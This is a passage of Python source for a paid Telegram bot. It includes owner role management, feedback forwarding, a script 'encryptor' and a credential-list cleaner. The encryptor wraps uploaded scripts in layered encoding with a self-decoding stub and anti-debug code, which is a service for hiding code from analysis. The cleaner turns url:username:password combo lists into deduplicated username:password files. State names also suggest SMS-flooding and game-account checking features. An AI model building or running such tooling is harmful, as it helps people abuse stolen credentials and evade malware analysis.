        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This command is for the owner only.", parse_mode="Markdown")
        return

    AWAITING_ROLE_USER_ID.add(user_id)
    message_text = (
        "📝 **Assign/Change User Role** 📝\n\n"
        "Please send the *User ID* (numbers only) of the user whose role you want to manage.\n"
        "*Example*: `123456789` (numbers only).\n\n"
        "⚠️ *Note*: You cannot change your own role through this menu."
    )
    keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_role_user_id_input(update: Update, context: CallbackContext):
    admin_id = update.message.from_user.id
    if admin_id not in AWAITING_ROLE_USER_ID:
        return
    
    try:
        target_user_id = int(update.message.text.strip())
        
        if target_user_id == ADMIN_ID:
            await update.message.reply_text("❌ **Operation Failed!** You cannot change your own role.", parse_mode="Markdown")
            AWAITING_ROLE_USER_ID.discard(admin_id)
            await admin_manage_roles(update, context)
            return

        AWAITING_ROLE_USER_ID.discard(admin_id)
        AWAITING_ROLE_SELECTION[admin_id] = target_user_id
        
        message_text = (
            f"⚙️ **Set Role for User ID:** `{target_user_id}`\n\n"
            f"*Current Role*: **{USER_ROLES.get(target_user_id, 'user').capitalize()}**\n\n"
            "Please select the *new role* for this user:"
        )
        
        keyboard = [
            [InlineKeyboardButton("👤 ʀᴇɢᴜʟᴀʀ ᴜsᴇʀ", callback_data=f"assign_role:{target_user_id}:user")],
            [InlineKeyboardButton("💼 ʀᴇsᴇʟʟᴇʀ", callback_data=f"assign_role:{target_user_id}:reseller")],
            [InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="cancel_action")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await update.message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

    except ValueError:
        await update.message.reply_text("❌ **Invalid Input!** Please send a valid User ID (numbers only).", parse_mode="Markdown")
        AWAITING_ROLE_USER_ID.discard(admin_id)
        await admin_manage_roles(update, context)

async def admin_assign_selected_role(update: Update, context: CallbackContext):
    query = update.callback_query
    admin_id = query.from_user.id
    await query.answer()

    if admin_id not in AWAITING_ROLE_SELECTION:
        await query.message.edit_text("⚠️ **Action Expired!** Please try again from 'Manage Roles'.", parse_mode="Markdown")
        return
    
    _, target_user_id_str, new_role = query.data.split(":")
    target_user_id = int(target_user_id_str)

    if new_role not in ["user", "reseller", "owner"]:
        await query.message.edit_text("❌ **Invalid Role Selected!** Please choose from the provided options.", parse_mode="Markdown")
        AWAITING_ROLE_SELECTION.pop(admin_id, None)
        await admin_manage_roles(update, context)
        return

    if target_user_id == ADMIN_ID and new_role != "owner":
        await query.message.edit_text("❌ **Operation Failed!** You cannot change the owner's role.", parse_mode="Markdown")
        AWAITING_ROLE_SELECTION.pop(admin_id, None)
        await admin_manage_roles(update, context)
        return
    
    USER_ROLES[target_user_id] = new_role
    if target_user_id not in USER_ACCESS:
        USER_ACCESS[target_user_id] = 0
        if target_user_id not in USER_STATS:
            USER_STATS[target_user_id] = {"generations": 0, "last_active": None}

    save_access()
    
    await query.message.edit_text(
        f"✅ **Role Assigned!**\n\n"
        f"User `{target_user_id}` has been successfully assigned the role: **{new_role.capitalize()}**.",
        parse_mode="Markdown"
    )
    logging.info(f"Admin {admin_id} assigned role '{new_role}' to user {target_user_id}")
    
    AWAITING_ROLE_SELECTION.pop(admin_id, None)
    await admin_manage_roles(update, context)

# ========== FEEDBACK FUNCTIONS ==========
async def prompt_feedback(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        logging.warning("prompt_feedback called with no effective message.")
        return

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        return

    AWAITING_FEEDBACK.add(user_id)
    message_text = (
        "💬 **- sᴇɴᴅ ʏᴏᴜʀ ғᴇᴇᴅʙᴀᴄᴋ -** 💬\n\n"
        "ᴘʟᴇᴀsᴇ ᴛʏᴘᴇ ʏᴏᴜʀ ғᴇᴇᴅʙᴀᴄᴋ ᴍᴇssᴀɢᴇ ʙᴇʟᴏᴡ. ʏᴏᴜ ᴄᴀɴ ᴀʟsᴏ sᴇɴᴅ ᴀ ᴘʜᴏᴛᴏ, ᴠɪᴅᴇᴏ, ᴏʀ ᴅᴏᴜᴍᴇɴᴛ ɪғ ɴᴇᴇᴅᴇᴅ.\n\n"
        "*ᴡᴇ ᴀᴘᴘʀᴇᴄɪᴀᴛᴇ ʏᴏᴜʀ ɪɴᴘᴜᴛ!*"
    )
    keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(text=message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(text=message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_feedback(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id not in AWAITING_FEEDBACK:
        return

    user = update.effective_user
    username = user.username or "N/A"
    first_name = user.first_name or ""
    last_name = user.last_name or ""
    full_name = f"{first_name} {last_name}".strip()

    access_info = USER_ACCESS.get(user_id)
    if user_id == ADMIN_ID:
        access_status_feedback = "ᴀᴅᴍɪɴɪsᴛʀᴀᴛᴏʀ"
    elif access_info is None and user_id in USER_ACCESS:
        access_status_feedback = "ʟɪғᴇᴛɪᴍᴇ ᴘʀᴇᴍɪᴜᴍ"
    elif access_info and access_info > datetime.datetime.now().timestamp():
        access_status_feedback = "ᴀᴄᴛɪᴠᴇ ᴘʀᴇᴍɪᴜᴍ"
    else:
        access_status_feedback = "ɴᴏ ᴀᴄᴄᴇss"
    
    current_role = USER_ROLES.get(user_id, "user").capitalize()

    header = (
        f"--- 💬 ɴᴇᴡ ғᴇᴇᴅʙᴀᴄᴋ ʀᴇᴄᴇɪᴠᴇᴅ 💬 ---\n"
        f"ғʀᴏᴍ: @{username} (ID: `{user_id}`)\n"
        f"ɴᴀᴍᴇ: {full_name}\n"
        f"ʀᴏʟᴇ: {current_role}\n"
        f"ᴀᴄᴄᴇss sᴛᴀᴛᴜs: {access_status_feedback}\n"
        f"ᴅᴀᴛᴇ & ᴛɪᴍᴇ: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        f"------------------------------------\n\n"
    )

    try:
        if update.message.text:
            await context.bot.send_message(
                chat_id=ADMIN_ID,
                text=header + update.message.text,
                parse_mode="Markdown"
            )
        elif update.message.photo:
            photo_file = await update.message.photo[-1].get_file()
            caption = (header + (update.message.caption or ""))[:1024]
            await context.bot.send_photo(
                chat_id=ADMIN_ID,
                photo=photo_file.file_id,
                caption=caption,
                parse_mode="Markdown"
            )
        elif update.message.document:
            doc_file = await update.message.document.get_file()
            caption = (header + (update.message.caption or ""))[:1024]
            await context.bot.send_document(
                chat_id=ADMIN_ID,
                document=doc_file.file_id,
                caption=caption,
                parse_mode="Markdown"
            )
        elif update.message.video:
            video_file = await update.message.video.get_file()
            caption = (header + (update.message.caption or ""))[:1024]
            await context.bot.send_video(
                chat_id=ADMIN_ID,
                video=video_file.file_id,
                caption=caption,
                parse_mode="Markdown"
            )
        else:
            await update.message.reply_text(
                "❌ **Unsupported Media Type!**\n\n"
                "Please send your feedback as text, a photo, video, or document.",
                parse_mode="Markdown"
            )
            return

        await update.message.reply_text(
            "✅ **ғᴇᴇᴅʙᴀᴄᴋ sᴇɴᴛ!**\n\n"
            "ᴛʜᴀɴᴋ ʏᴏᴜ ғᴏʀ ʏᴏᴜʀ ᴠᴀʟᴜᴀʙʟᴇ ɪɴᴘᴜᴛ. We've sent it to the admin!",
            parse_mode="Markdown"
        )
        logging.info(f"Feedback received from user {user_id}")

    except Exception as e:
        logging.error(f"Error sending feedback to admin from user {user_id}: {e}")
        await update.message.reply_text(
            "❌ **Error Sending Feedback!**\n\n"
            "An unexpected error occurred. Please try again later.",
            parse_mode="Markdown"
        )
    finally:
        AWAITING_FEEDBACK.discard(user_id)
        await start(update, context)

# ========== CANCEL ACTION ==========
async def cancel_action(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("cancel_action called with no effective message.")
        return

    user_id = update.effective_user.id
    
    AWAITING_KEY_INPUT.discard(user_id)
    AWAITING_REVOKE_USER.discard(user_id)
    AWAITING_ANNOUNCEMENT.discard(user_id)
    AWAITING_KEY_DURATION.discard(user_id)
    AWAITING_DELETE_KEY.discard(user_id)
    AWAITING_ROLE_USER_ID.discard(user_id)
    AWAITING_ROLE_SELECTION.pop(user_id, None)
    AWAITING_FEEDBACK.discard(user_id)
    AWAITING_KEY_COUNT.discard(user_id)
    AWAITING_FILE_UPLOAD.discard(user_id)
    AWAITING_NETEASE_FILE.discard(user_id)
    AWAITING_ROBLOX_FILE.discard(user_id)
    AWAITING_SMS_NUMBER.discard(user_id)
    AWAITING_SMS_AMOUNT.discard(user_id)
    AWAITING_SMS_SERVICES.discard(user_id)
    AWAITING_CUSTOM_SENDER.discard(user_id)
    AWAITING_CUSTOM_MESSAGE.discard(user_id)
    
    context.user_data.pop('enc_method', None)
    context.user_data.pop('enc_count', None)
    context.user_data.pop('keys_to_generate_count', None)
    context.user_data.pop('enc_page', None)
    context.user_data.pop('remover_option', None)
    context.user_data.pop('sms_target_number', None)
    context.user_data.pop('sms_amount', None)
    context.user_data.pop('sms_selected_services', None)
    context.user_data.pop('sms_sender_name', None)
    context.user_data.pop('sms_message', None)
    
    if user_id in CHECKING_IN_PROGRESS:
        del CHECKING_IN_PROGRESS[user_id]
    
    if update.callback_query:
        await update.callback_query.answer("Operation cancelled.", show_alert=False)
        if is_at_least_role(user_id, "owner"):
            await admin_panel(update, context)
        else:
            await start(update, context, edit_message_id=current_message.message_id)
    else:
        if is_at_least_role(user_id, "owner"):
            await admin_panel(update, context)
        else:
            await start(update, context)

# ========== ENCRYPTION FUNCTIONS ==========
async def start_encryption(update: Update, context: CallbackContext) -> int:
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        logging.warning("start_encryption called with no effective message.")
        return ConversationHandler.END

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɴɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɴɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        return ConversationHandler.END

    if not has_access(user_id):
        if update.callback_query:
            await current_message.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 **Premium Access Required!**\n\n"
                "You need active premium access to use the Python Encryptor. Please use an access key or contact @cluddydumpy to purchase access.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 **Premium Access Required!**\n\n"
                "You need active premium access to use the Python Encryptor. Please use an access key or contact @cluddydumpy to purchase access.",
                parse_mode="Markdown"
            )
        return ConversationHandler.END

    context.user_data['enc_page'] = 0
    reply_markup_methods = build_encryption_keyboard(context.user_data['enc_page'])
    message_text = (
        "🔐 *Python Encryptor Initiated!* 🔐\n\n"
        "Welcome to the advanced Python script protection suite!\n"
        "Choose your desired encryption enchantment from the options below to transform your scripts. ✨"
    )
    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup_methods, parse_mode='Markdown')
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup_methods, parse_mode='Markdown')
    return SELECTING_ENC_METHOD

async def enc_handle_pagination(update: Update, context: CallbackContext) -> int:
    query = update.callback_query
    await query.answer()

    current_message: Message = query.message

    try:
        new_page = int(query.data.split('_')[2])
    except (IndexError, ValueError):
        await query.answer("Invalid page action.", show_alert=True)
        return SELECTING_ENC_METHOD

    context.user_data['enc_page'] = new_page
    
    reply_markup_methods = build_encryption_keyboard(context.user_data['enc_page'])
    await current_message.edit_reply_markup(reply_markup=reply_markup_methods)
    
    return SELECTING_ENC_METHOD

async def handle_enc_method_callback(update: Update, context: CallbackContext) -> int:
    query = update.callback_query
    await query.answer()

    current_message: Message = query.message

    try:
        method_str = query.data.replace("enc_method_", "")
        method = int(method_str)
        
        if not (1 <= method <= 44 and method != 43):
            await current_message.edit_text("⛔️ Invalid method number. Please select a valid number from 1-42 or 44. ⛔️", parse_mode='Markdown')
            await current_message.reply_text("Please choose an encryption method:", reply_markup=build_encryption_keyboard(context.user_data.get('enc_page', 0)), parse_mode='Markdown')
            return SELECTING_ENC_METHOD
        
        context.user_data['enc_method'] = method
        await current_message.edit_text(
            f"✅ Method selected: *`{method}. {ENCRYPTION_METHODS_DISPLAY.get(method, 'Unknown Method')}`*.\n\n"
            f"Now, for the magic touch! 🪄 Please enter the *encode count* (a number between `1` and `10`). "
            "Higher counts mean stronger encryption, but might take longer! ⏳",
            parse_mode="Markdown"
        )
        context.user_data.pop('enc_page', None)
        return SELECTING_ENC_COUNT
    except ValueError:
        await current_message.edit_text("🔢 Invalid input. Please choose a method using the buttons. 🔢", parse_mode='Markdown')
        await current_message.reply_text("Please choose an encryption method:", reply_markup=build_encryption_keyboard(context.user_data.get('enc_page', 0)), parse_mode='Markdown')
        return SELECTING_ENC_METHOD

async def select_enc_method(update: Update, context: CallbackContext) -> int:
    current_message: Message = update.message
    if not current_message:
        logging.warning("select_enc_method called with no effective message.")
        return SELECTING_ENC_METHOD

    try:
        method = int(update.message.text)
        if not (1 <= method <= 44 and method != 43):
            await current_message.reply_text("⛔️ Invalid method number. Please select a valid number from 1-42 or 44. ⛔️", parse_mode="Markdown")
            await current_message.reply_text("Please choose an encryption method:", reply_markup=build_encryption_keyboard(context.user_data.get('enc_page', 0)), parse_mode="Markdown")
            return SELECTING_ENC_METHOD
        
        context.user_data['enc_method'] = method
        await current_message.reply_text(
            f"✅ Method selected: *`{method}. {ENCRYPTION_METHODS_DISPLAY.get(method, 'Unknown Method')}`*.\n\n"
            f"Now, for the magic touch! 🪄 Please enter the *encode count* (a number between `1` and `10`). "
            "Higher counts mean stronger encryption, but might take longer! ⏳",
            parse_mode="Markdown"
        )
        context.user_data.pop('enc_page', None)
        return SELECTING_ENC_COUNT
    except ValueError:
        await current_message.reply_text("🔢 Invalid input. Please send a *number* corresponding to your chosen method. 🔢", parse_mode="Markdown")
        await current_message.reply_text("Please choose an encryption method:", reply_markup=build_encryption_keyboard(context.user_data.get('enc_page', 0)), parse_mode='Markdown')
        return SELECTING_ENC_METHOD

async def select_enc_count(update: Update, context: CallbackContext) -> int:
    current_message: Message = update.message
    if not current_message:
        logging.warning("select_enc_count called with no effective message.")
        return SELECTING_ENC_COUNT

    try:
        count = int(update.message.text)
        if not (1 <= count <= 10):
            await current_message.reply_text("⚠️ Encode count must be between `1` and `10`. Please try again! ⚠️", parse_mode="Markdown")
            return SELECTING_ENC_COUNT
        
        context.user_data['enc_count'] = count
        await current_message.reply_text(
            f"✨ Encode count set to: `{count}`. Perfect!\n\n"
            f"Almost there! Now, please *upload your Python file (.py)*. "
            "Only `.py` scripts are accepted for this transformation! 🐍",
            parse_mode="Markdown"
        )
        return UPLOADING_ENC_FILE
    except ValueError:
        await current_message.reply_text("🔢 Invalid input. Please send a *number* for the encode count. 🔢", parse_mode="Markdown")
        return SELECTING_ENC_COUNT

async def handle_enc_file_upload(update: Update, context: CallbackContext) -> int:
    current_message: Message = update.message
    if not current_message:
        logging.warning("handle_enc_file_upload called with no effective message.")
        return UPLOADING_ENC_FILE

    document = update.message.document

    if not document.file_name.lower().endswith('.py'):
        await current_message.reply_text("❌ That doesn't look like a Python file. Please upload a `.py` file to proceed. ❌", parse_mode="Markdown")
        return UPLOADING_ENC_FILE

    enc_method = context.user_data.get('enc_method')
    enc_count = context.user_data.get('enc_count')

    if enc_method is None or enc_count is None:
        await current_message.reply_text(
            "Oops! It seems your encryption preferences were lost. "
            "Please start over using /start to select them again. 🔄",
            parse_mode="Markdown"
        )
        return ConversationHandler.END

    await current_message.reply_text(
        f"📩 Received file: `{document.file_name}`. Powering up the encryptor... "
        f"Applying method: `{enc_method}` ({ENCRYPTION_METHODS_DISPLAY.get(enc_method, 'Unknown Method')}) "
        f"with `{enc_count}` layers of encryption. "
        "This might take a moment. Please wait patiently. ✨",
        parse_mode="Markdown"
    )

    try:
        file = await document.get_file()
        file_content_bytes = await file.download_as_bytearray()
        file_content_str = file_content_bytes.decode('utf-8', errors='replace')
    except Exception as e:
        logging.error(f"Error downloading file: {e}")
        await current_message.reply_text(
            "❌ **Download Error!** Could not download the file. Please try again.",
            parse_mode="Markdown"
        )
        return ConversationHandler.END

    loading_steps = [
        "🔒 [20%] Initializing encryption protocol...",
        "🔐 [40%] Setting up encryption layers...",
        "🛡️ [60%] Applying security transformations...",
        "⚙️ [80%] Finalizing encrypted output...",
        "✅ [100%] Encryption complete!"
    ]

    status_msg = await current_message.reply_text(loading_steps[0], parse_mode="Markdown")
    
    for step in loading_steps[1:]:
        try:
            await asyncio.sleep(1)
            await status_msg.edit_text(step, parse_mode="Markdown")
        except BadRequest:
            pass

    try:
        aes_key_for_this_enc = None
        xor_key_for_decoder = None

        if enc_method == 42:
            aes_key_for_this_enc = AES_KEY

        encryption_result = await encrypt_data_async(file_content_str, enc_method, enc_count)
        
        if enc_method == 44:
            encrypted_data, xor_key_for_decoder = encryption_result
        else:
            encrypted_data = encryption_result

        if not isinstance(encrypted_data, bytes):
            encrypted_data = encrypted_data if isinstance(encrypted_data, bytes) else str(encrypted_data).encode('utf-8')

        decoder_stub = generate_decoder_stub(enc_method, aes_key_for_this_enc, xor_key_for_decoder)
        
        if isinstance(encrypted_data, bytes):
            encrypted_data_str = base64.b64encode(encrypted_data).decode('utf-8')
        else:
            encrypted_data_str = base64.b64encode(encrypted_data.encode('utf-8')).decode('utf-8')

        final_script_content = decoder_stub.format(repr(encrypted_data_str))
        
        # Add anti-debug code at the beginning
        final_script_content = anti_debug_code() + "\n\n" + final_script_content
        
        timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        method_display = ENCRYPTION_METHODS_DISPLAY.get(enc_method, f"Method_{enc_method}")
        clean_method_name = re.sub(r'[^\w\-_\. ]', '_', method_display)
        encrypted_filename = f"encrypted_{clean_method_name}_{timestamp}.py"
        
        encrypted_filepath = GENERATED_DIR / encrypted_filename
        
        with open(encrypted_filepath, 'w', encoding='utf-8') as f:
            f.write(final_script_content)

        with open(encrypted_filepath, 'rb') as f:
            caption = (
                f"🔐 **Python Encryption Successful!** 🔐\n\n"
                f"📄 **Original File:** `{document.file_name}`\n"
                f"🔢 **Method Used:** `{method}. {method_display}`\n"
                f"📊 **Layers Applied:** `{enc_count}`\n"
                f"🛡️ **Security Level:** `{enc_method}`\n"
                f"⏰ **Encrypted On:** `{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}`\n\n"
                f"✨ **Features:**\n"
                f"• Anti-debug protection in Aceqteed\n"
                f"• Multi-layer encryption applied\n"
                f"• Self-decoding mechanism\n"
                f"• File auto-deletes in 5 minutes\n\n"
                f"⚠️ **Note:** This file will self-delete in 5 minutes for security."
            )
            
            await context.bot.send_document(
                chat_id=update.effective_chat.id,
                document=f,
                filename=encrypted_filename,
                caption=caption,
                parse_mode="Markdown"
            )

        asyncio.create_task(delete_generated_file(encrypted_filepath))
        
        # Send completion message
        await current_message.reply_text(
            "🎉 **Encryption Process Complete!** 🎉\n\n"
            "Your Python script has been successfully encrypted with the highest level of protection available!\n\n"
            "✅ **What's Next:**\n"
            "1. Download the encrypted file above\n"
            "2. The file contains a self-decoding mechanism\n"
            "3. It will automatically delete in 5 minutes\n"
            "4. For maximum security, use the file immediately\n\n"
            "🛡️ **Security Features Applied:**\n"
            "• Multi-layer encryption\n"
            "• Anti-debug protection\n"
            "• Self-contained decryption\n"
            "• Auto-expiration system",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔐 ᴇɴᴄʀʏᴘᴛ ᴀɴᴏᴛʜᴇʀ ғɪʟᴇ", callback_data="start_encryption")],
                [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]
            ])
        )

        logging.info(f"User {update.effective_user.id} encrypted file {document.file_name} with method {enc_method}, count {enc_count}")

    except SyntaxError as e:
        error_msg = f"❌ **Syntax Error in Your Script!**\n\nYour Python file contains syntax errors that prevent encryption.\n\n**Error Details:**\n```\n{str(e)}\n```\n\nPlease fix the errors and try again."
        await status_msg.edit_text(error_msg, parse_mode="Markdown")
        logging.error(f"Syntax error during encryption: {e}")
    except Exception as e:
        error_msg = f"❌ **Encryption Failed!**\n\nAn unexpected error occurred during encryption.\n\n**Error:** `{str(e)}`\n\nPlease try again with a different method or file."
        await status_msg.edit_text(error_msg, parse_mode="Markdown")
        logging.error(f"Error during encryption process: {e}")

    context.user_data.pop('enc_method', None)
    context.user_data.pop('enc_count', None)
    context.user_data.pop('enc_page', None)
    
    return ConversationHandler.END

async def cancel_encryption(update: Update, context: CallbackContext) -> int:
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("cancel_encryption called with no effective message.")
        return ConversationHandler.END

    user_id = update.effective_user.id
    
    context.user_data.pop('enc_method', None)
    context.user_data.pop('enc_count', None)
    context.user_data.pop('enc_page', None)
    
    await current_message.reply_text(
        "❌ **Encryption cancelled.**\n\nReturning to main menu...",
        parse_mode="Markdown"
    )
    
    await start(update, context)
    return ConversationHandler.END

# ========== URL & DUPLICATE REMOVER FUNCTIONS ==========
async def url_duplicate_remover_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        return

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        await current_message.edit_text("🛠️ **Bot is under maintenance!**", parse_mode="Markdown")
        return

    if not has_access(user_id):
        await current_message.edit_text("🔒 **Premium access required!**", parse_mode="Markdown")
        return

    keyboard = [
        [InlineKeyboardButton("🔗 ʀᴇᴍᴏᴠᴇ ᴜʀʟs", callback_data="remove_urls")],
        [InlineKeyboardButton("🧹 ʀᴇᴍᴏᴠᴇ ᴅᴜᴘʟɪᴄᴀᴛᴇs", callback_data="remove_duplicates")],
        [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    message_text = (
        "🛠️ **ᴜʀʟ & ᴅᴜᴘʟɪᴄᴀᴛᴇ ʀᴇᴍᴏᴠᴇʀ** 🛠️\n\n"
        "Choose an option to process your files:\n\n"
        "• **ʀᴇᴍᴏᴠᴇ ᴜʀʟs**: Extract only username:password from lines containing URLs\n"
        "• **ʀᴇᴍᴏᴠᴇ ᴅᴜᴘʟɪᴄᴀᴛᴇs**: Remove duplicate credentials from your file\n\n"
        "📝 *sᴜᴘᴘᴏʀᴛ ғᴏʀᴍᴀᴛs*: Text files with credentials in format `username:password` or `url:username:password`"
    )

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def start_url_removal(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message
    await current_message.edit_text(
        "🔗 **ᴜʀʟ ʀᴇᴍᴏᴠᴀʟ ᴛᴏᴏʟ**\n\n"
        "Please upload a text file containing credentials.\n\n"
        "📝 *ғᴏʀᴍᴀᴛ ᴇxᴀᴍᴘʟᴇs:*\n"
        "• `https://example.com:username:password`\n"
        "• `username:password`\n"
        "• Any format with URLs and credentials\n\n"
        "The tool will extract only the `username:password` parts.",
        parse_mode="Markdown"
    )
    context.user_data['remover_option'] = 'remove_urls'
    AWAITING_FILE_UPLOAD.add(update.effective_user.id)

async def start_duplicate_removal(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message
    await current_message.edit_text(
        "🧹 **ᴅᴜᴘʟɪᴄᴀᴛᴇ ʀᴇᴍᴏᴠᴀʟ ᴛᴏᴏʟ**\n\n"
        "Please upload a text file containing credentials.\n\n"
        "📝 *ғᴏʀᴍᴀᴛ ᴇxᴀᴍᴘʟᴇs:*\n"
        "• `username:password`\n"
        "• Any credentials format\n\n"
        "The tool will remove all duplicate entries and keep only unique credentials.",
        parse_mode="Markdown"
    )
    context.user_data['remover_option'] = 'remove_duplicates'
    AWAITING_FILE_UPLOAD.add(update.effective_user.id)

async def handle_file_processing(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id not in AWAITING_FILE_UPLOAD:
        return

    document = update.message.document
    
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ **Please upload a .txt file!**")
        AWAITING_FILE_UPLOAD.discard(user_id)
        return

    processing_msg = await update.message.reply_text("📥 **Downloading file...**")

    try:
        file = await document.get_file()
        file_content = await file.download_as_bytearray()
        
        # Save uploaded file temporarily
        input_filename = f"temp_upload_{user_id}_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        input_filepath = GENERATED_DIR / input_filename
        
        with open(input_filepath, "wb") as f:
            f.write(file_content)
        
        # Process the file
        remover = URLDuplicateRemover()
        option = context.user_data.get('remover_option')
        
        if option == 'remove_urls':
            await processing_msg.edit_text("🔗 **ʀᴇᴍᴏᴠɪɴɢ ᴜʀʟs ᴀɴᴅ ᴇxᴛʀᴀᴄᴛɪɴɢ ᴄʀᴇᴅᴇɴᴛɪᴀʟs...**")
            remove_duplicates = False
            process_type = "URL removal"
        else:  # remove_duplicates
            await processing_msg.edit_text("🧹 **ʀᴇᴍᴏᴠɪɴɢ ᴅᴜᴘʟɪᴄᴀᴛᴇs ᴄʀᴇᴅᴇɴᴛɪᴀʟs...**")
            remove_duplicates = True
            process_type = "duplicate removal"
        
        # Create output filename
        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        if option == 'remove_urls':
            output_filename = f"url_removed_{timestamp}.txt"
        else:
            output_filename = f"duplicates_removed_{timestamp}.txt"
        
        output_filepath = GENERATED_DIR / output_filename
        
        # Process the file
        success, processed, saved = remover.process_file(input_filepath, output_filepath, remove_duplicates)
        
        if success and saved > 0:
            # Send the processed file
            with open(output_filepath, "rb") as f:
                caption = (
                    f"✅ **{process_type.capitalize()} Complete!** ✅\n\n"
                    f"📊 **Processing Statistics:**\n"
                    f"• Processed lines: **{processed}**\n"
                    f"• Saved credentials: **{saved}**\n"
                    f"• Success rate: **{(saved/processed*100):.2f}%**\n\n"
                    f"📁 **Original file:** `{document.file_name}`\n"
                    f"🔄 **Processing type:** {process_type}\n"
                    f"⏰ **Processed on:** {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                    f"✨ *File will auto-delete in 5 minutes for security*"
                )
                
                await context.bot.send_document(
                    chat_id=update.message.chat_id,
                    document=f,
                    filename=output_filename,
                    caption=caption,
                    parse_mode="Markdown"
                )
            
            # Schedule file deletion
            asyncio.create_task(delete_generated_file(input_filepath))
            asyncio.create_task(delete_generated_file(output_filepath))
            
        else:
            await processing_msg.edit_text(
                f"❌ **Processing Failed!**\n\n"
                f"No valid credentials found or file processing error.\n"
                f"• Processed lines: {processed}\n"
                f"• Saved credentials: {saved}",
                parse_mode="Markdown"
            )
            
            # Clean up temporary files
            if os.path.exists(input_filepath):
                os.remove(input_filepath)
            if os.path.exists(output_filepath):
                os.remove(output_filepath)

    except Exception as e:
        await processing_msg.edit_text(f"❌ **Error processing file:** `{str(e)}`", parse_mode="Markdown")
